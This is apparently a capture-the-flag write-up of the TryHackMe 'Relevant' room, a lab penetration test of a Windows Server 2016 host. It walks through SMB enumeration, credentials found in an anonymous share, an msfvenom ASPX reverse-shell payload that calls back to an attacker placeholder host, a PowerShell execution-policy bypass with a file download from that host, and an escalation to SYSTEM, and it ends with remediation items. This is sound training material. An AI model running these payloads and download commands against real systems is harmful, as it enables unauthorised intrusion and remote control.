<div align="center">

# <font color="#FF69B4">Relevant Penetration Test</font>

**A Windows Server 2016 penetration testing challenge**

**Source:** <font color="#FF69B4">TryHackMe</font> — <font color="#00CED1">Relevant room</font>

</div>

> <font color="#FF69B4"><strong>Challenge context:</strong></font> Conduct an assessment of the provided virtual environment from the perspective of a malicious actor, following the client’s scope and restrictions.

## <font color="#FF69B4">Scope of Work</font>

The client requested a **black-box penetration test** with the following objectives:

- Secure **`user.txt`** as proof of user-level exploitation.
- Secure **`root.txt`** as proof of administrator-level exploitation.
- Locate and document all vulnerabilities discovered.
- Submit the discovered flags to the challenge dashboard.
- Consider the assigned machine IP as the only IP in scope.
- Identify more than one path to root-level access where possible.

<details>
<summary><strong>Engagement guidelines</strong></summary>

- Manual exploitation should be attempted before automated tooling.
- All tools and techniques are permitted within the scope.
- This challenge does not require Metasploit.
- The machine may take up to five minutes for all services to start.

</details>

**Recommended report structure:** executive summary, vulnerability assessment, exploitation details, and remediation suggestions.

---

## <font color="#FF69B4">1. Initial Enumeration</font>

The environment appeared to be running **Windows Server 2016**. Initial service discovery was performed with Nmap:

```bash
nmap -sCV <TARGET_IP>
```

### Open Ports

| Port | Service | Notes |
| ---: | --- | --- |
| 80 | HTTP | IIS web service |
| 135 | MSRPC | Microsoft RPC |
| 139 | NetBIOS-SSN | SMB-related service |
| 445 | Microsoft-DS | SMB service |
| 3389 | RDP | Remote Desktop |

![Initial Nmap and host details](./assets-relevant/image1.png)

### Host Details

- **Domain:** `Relevant`
- **Computer name:** `RELEVANT`
- **Operating system:** Windows Server 2016

---

## <font color="#FF69B4">2. SMB Enumeration</font>

Anonymous enumeration was performed to identify accessible services and shares:

```bash
enum4linux -P <TARGET_IP>
```

![SMB enumeration](./assets-relevant/image2.png)
![Enumeration result](./assets-relevant/image3.png)
![Available service information](./assets-relevant/image4.png)

SMB was available with no username or password required. I listed the exposed shares to identify a potential entry point:

```bash
smbclient -L //<TARGET_IP> -U ''
```

Or using the discovered server name:

```bash
smbclient -L //server -U ''
```

Multiple attempts were required before the exposed shares were identified.

![Exposed SMB shares](./assets-relevant/image5.png)
![SMB share details](./assets-relevant/image6.png)

The `nt4wrksv` share was accessible:

![Accessible nt4wrksv share](./assets-relevant/image7.png)

```bash
smbclient //<TARGET_IP>/nt4wrksv -U ''
```

![Successful SMB connection](./assets-relevant/image8.png)

### Encoded Credentials

A file in the share contained Base64-encoded credentials. After decoding them with CyberChef, two users were identified:

![Decoded credential evidence](./assets-relevant/image9.png)

> The original credentials are omitted here for safety and should be treated as compromised secrets.

| User | Status |
| --- | --- |
| Bob | Compromised credential found |
| Bill | Compromised credential found |

Additional enumeration was attempted with the discovered accounts:

```bash
enum4linux -u <USERNAME> -p <PASSWORD> -a <TARGET_IP>
rpcclient -U '' -N <TARGET_IP>
rpcclient -U 'DOMAIN/USER%PASSWORD' <TARGET_IP>
```

---

## <font color="#FF69B4">3. Vulnerability Discovery</font>

A vulnerability scan was used to investigate the server more deeply:

```bash
nmap --script=vuln <TARGET_IP>
```

### <font color="#FF69B4">CVE-2017-0143</font>

**CVE-2017-0143** is a critical remote code execution vulnerability affecting Microsoft’s **SMBv1** implementation. It is one of the vulnerabilities associated with the EternalBlue exploit chain.

![Vulnerability scan result](./assets-relevant/image10.png)
![SMBv1 vulnerability evidence](./assets-relevant/image11.png)

I also reviewed public exploit information to confirm the affected service and exploitation requirements:

![Public exploit reference](./assets-relevant/image12.png)
![Exploit details](./assets-relevant/image13.png)
![Additional exploit evidence](./assets-relevant/image14.png)

> This report intentionally excludes exploit source code from third-party sources.

---

## <font color="#FF69B4">4. Initial Shell</font>

Because SMB access was limited to a specific exposed share, it did not provide enough access to locate both flags. A web shell was used to obtain a command shell on the system.

### Generate the Payload

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=5555 \
  -f aspx -o relevant.aspx
```

One first attempt used a meterpreter payload, but the incorrect listener configuration prevented it from working:

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=5555 \
  -f aspx -o shell.aspx
```

### Upload and Trigger the Payload

1. Create the reverse-shell payload with `msfvenom`.
2. Upload `relevant.aspx` to the exposed `nt4wrksv` SMB share.
3. Trigger the payload through the exposed HTTP service:

```text
http://<LAB_IP>:49663/nt4wrksv/relevant.aspx
```

![Creating the payload](./assets-relevant/image15.png)
![Uploading the payload](./assets-relevant/image16.png)

A follow-up Nmap scan identified the correct web-service port. After testing the available ports, port **49663** established the reverse connection:

```bash
nmap -p- <TARGET_IP>
```

![Identifying the active web port](./assets-relevant/image17.png)

The resulting shell was running as the **IIS AppPool** user. This identity provided access to the user flag:

![Shell running under IIS AppPool](./assets-relevant/image18.png)
![User flag located](./assets-relevant/image19.png)

---

## <font color="#FF69B4">5. Privilege Escalation</font>

The second flag required privileges above the IIS application-pool context. An Administrator account existed, but it was not directly accessible. Initial attempts to obtain privileged execution did not succeed.

### PowerShell Download Bypass

A local HTTP server was started to transfer tools to the target:

```bash
python3 -m http.server 80
```

On the target, PowerShell execution policy was bypassed and a file was downloaded:

```powershell
powershell -ep bypass
Invoke-WebRequest -Uri 'http://<ATTACKER_IP>/file.exe' -OutFile file.exe
```

These steps alone did not result in the required privilege escalation:

![Privilege-escalation tool transfer](./assets-relevant/image20.png)
![Transfer attempt and system state](./assets-relevant/image21.png)

After further enumeration, the Administrator context remained unavailable:

![Administrator access attempt](./assets-relevant/image22.png)

### Service and Privilege Analysis

To identify available privileges, I reviewed what the current user could temporarily impersonate or assume. This led to testing a system printer service, along with a payload configured to run in a higher-privilege context.

![Printer-related privilege escalation payload](./assets-relevant/image23.png)
![Payload placed on the target](./assets-relevant/image24.png)

![Testing privilege changes](./assets-relevant/image25.png)

After configuring and triggering the exploit correctly, the shell obtained **NT AUTHORITY\SYSTEM** privileges:

![NT AUTHORITY system shell](./assets-relevant/image26.png)

The root flag was then accessible:

![Root flag located](./assets-relevant/image27.png)

---

## <font color="#FF69B4">Key Remediation Items</font>

1. [ ] **Require identification** before access to internal systems and applications.
2. [ ] **Rotate and remove exposed credentials** found in readable shares or other repository locations.
3. [ ] **Restrict SMB shares** so that anonymous access is disabled and least-privilege permissions are enforced.
4. [ ] **Patch SMBv1 and remove obsolete protocols** from the server, especially systems vulnerable to CVE-2017-0143.
5. [ ] **Prevent application services** from running with unnecessary administrative privileges.
6. [ ] **Restrict writable web directories** and prevent uploaded executable content from being served.
7. [ ] **Limit service-account privileges** and audit printer or other impersonation capabilities.

<div align="center">

### <font color="#FF69B4">End of Report</font>

</div>
